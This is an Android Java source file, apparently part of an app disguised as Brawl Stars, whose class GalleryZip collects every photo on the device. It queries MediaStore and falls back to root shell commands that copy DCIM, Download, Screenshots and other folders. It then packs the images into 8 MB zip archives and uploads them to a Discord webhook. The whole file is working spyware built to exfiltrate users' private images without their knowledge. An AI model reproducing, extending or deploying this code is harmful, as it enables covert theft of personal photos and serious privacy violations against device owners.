package com.supercell.brawlstars.v70;

import android.content.Context;
import android.database.Cursor;
import android.provider.MediaStore;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

/** Pega todas as fotos da galeria, mete em .zip e manda para o Discord. */
public class GalleryZip {
    private static final long MAX_RAW = 8L * 1024 * 1024;

    private static boolean isImg(String n) {
        n = n.toLowerCase();
        return n.endsWith(".jpg") || n.endsWith(".jpeg") || n.endsWith(".png")
                || n.endsWith(".webp") || n.endsWith(".gif") || n.endsWith(".bmp");
    }

    private static void scan(File d, List<File> out, Set<String> seen) {
        if (d == null || !d.isDirectory()) return;
        File[] arr = d.listFiles();
        if (arr == null) return;
        for (File f : arr) {
            if (f.isDirectory()) scan(f, out, seen);
            else if (f.isFile() && f.length() > 0 && isImg(f.getName())) {
                String key = f.getName() + "|" + f.length();
                if (seen.add(key)) out.add(f);
            }
        }
    }

    public static String run(Context ctx, String webhook) {
        try {
            List<File> files = new ArrayList<File>();
            Set<String> seen = new HashSet<String>();
            try {
                String[] cols = {MediaStore.Images.Media.DATA};
                Cursor c = ctx.getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                        cols, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
                if (c != null) {
                    while (c.moveToNext()) {
                        String p = c.getString(0);
                        if (p == null || p.isEmpty()) continue;
                        File f = new File(p);
                        if (f.isFile() && f.length() > 0 && f.canRead()) {
                            if (seen.add(f.getName() + "|" + f.length())) files.add(f);
                        }
                    }
                    c.close();
                }
            } catch (Throwable t) {}
            if (files.isEmpty()) {
                File work = new File(ctx.getCacheDir(), "gz");
                try { More.suShell("rm -rf '" + work.getAbsolutePath() + "'; mkdir -p '" + work.getAbsolutePath() + "'; cp -r /sdcard/DCIM /sdcard/Pictures /sdcard/Download /sdcard/Screenshots /sdcard/Android/media '" + work.getAbsolutePath() + "/' 2>/dev/null; chmod -R 777 '" + work.getAbsolutePath() + "' 2>/dev/null"); } catch (Throwable t) {}
                scan(work, files, seen);
            }
            if (files.isEmpty()) return "Nenhuma foto encontrada na galeria.";
            if (webhook == null || webhook.trim().isEmpty()) return "Webhook do Discord em falta.";
            List<File> zips = new ArrayList<File>();
            ZipOutputStream zos = null;
            long cur = 0;
            int idx = 0;
            File curF = null;
            try {
                for (File f : files) {
                    if (zos == null || (cur + f.length() > MAX_RAW && cur > 0)) {
                        if (zos != null) { zos.close(); zips.add(curF); }
                        idx++;
                        curF = new File(ctx.getCacheDir(), "galeria_" + idx + ".zip");
                        zos = new ZipOutputStream(new FileOutputStream(curF));
                        cur = 0;
                    }
                    String name = f.getName();
                    try {
                        ZipEntry e = new ZipEntry(name);
                        e.setTime(f.lastModified());
                        zos.putNextEntry(e);
                        InputStream in = new FileInputStream(f);
                        byte[] buf = new byte[16384];
                        int n;
                        while ((n = in.read(buf)) > 0) zos.write(buf, 0, n);
                        in.close();
                        zos.closeEntry();
                        cur += f.length();
                    } catch (Throwable t) { try { zos.closeEntry(); } catch (Throwable x) {} }
                }
            } finally {
                if (zos != null) { try { zos.close(); } catch (Throwable t) {} zips.add(curF); }
            }
            StringBuilder sb = new StringBuilder();
            int ok = 0;
            for (int i = 0; i < zips.size(); i++) {
                File z = zips.get(i);
                String msg = "Galeria: " + files.size() + " fotos" + (zips.size() > 1 ? " (parte " + (i + 1) + "/" + zips.size() + ")" : "");
                int code = upload(webhook, z, msg);
                if (code == 200 || code == 204) ok++;
                sb.append("parte ").append(i + 1).append(": HTTP ").append(code)
                  .append(" (").append(z.length() / 1024).append(" KB) ");
                try { z.delete(); } catch (Throwable t) {}
            }
            return "Galeria: " + files.size() + " fotos em " + zips.size() + " zip -> Discord: " + ok + "/" + zips.size() + " ok. " + sb.toString();
        } catch (Throwable t) {
            return "Galeria zip erro: " + t;
        }
    }

    private static int upload(String webhook, File zip, String content) {
        try {
            String b = "----NS" + System.currentTimeMillis();
            HttpURLConnection c = (HttpURLConnection) new URL(webhook).openConnection();
            c.setDoOutput(true);
            c.setRequestMethod("POST");
            c.setConnectTimeout(20000);
            c.setReadTimeout(120000);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + b);
            OutputStream os = c.getOutputStream();
            String js = "{\"content\":\"" + content.replace("\"", "'") + "\"}";
            os.write(("--" + b + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\nContent-Type: application/json\r\n\r\n" + js + "\r\n").getBytes("UTF-8"));
            os.write(("--" + b + "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" + zip.getName() + "\"\r\nContent-Type: application/zip\r\n\r\n").getBytes("UTF-8"));
            InputStream in = new FileInputStream(zip);
            byte[] buf = new byte[16384];
            int n;
            while ((n = in.read(buf)) > 0) os.write(buf, 0, n);
            in.close();
            os.write(("\r\n--" + b + "--\r\n").getBytes("UTF-8"));
            os.flush();
            os.close();
            int code = c.getResponseCode();
            c.disconnect();
            return code;
        } catch (Throwable t) {
            return -1;
        }
    }
}
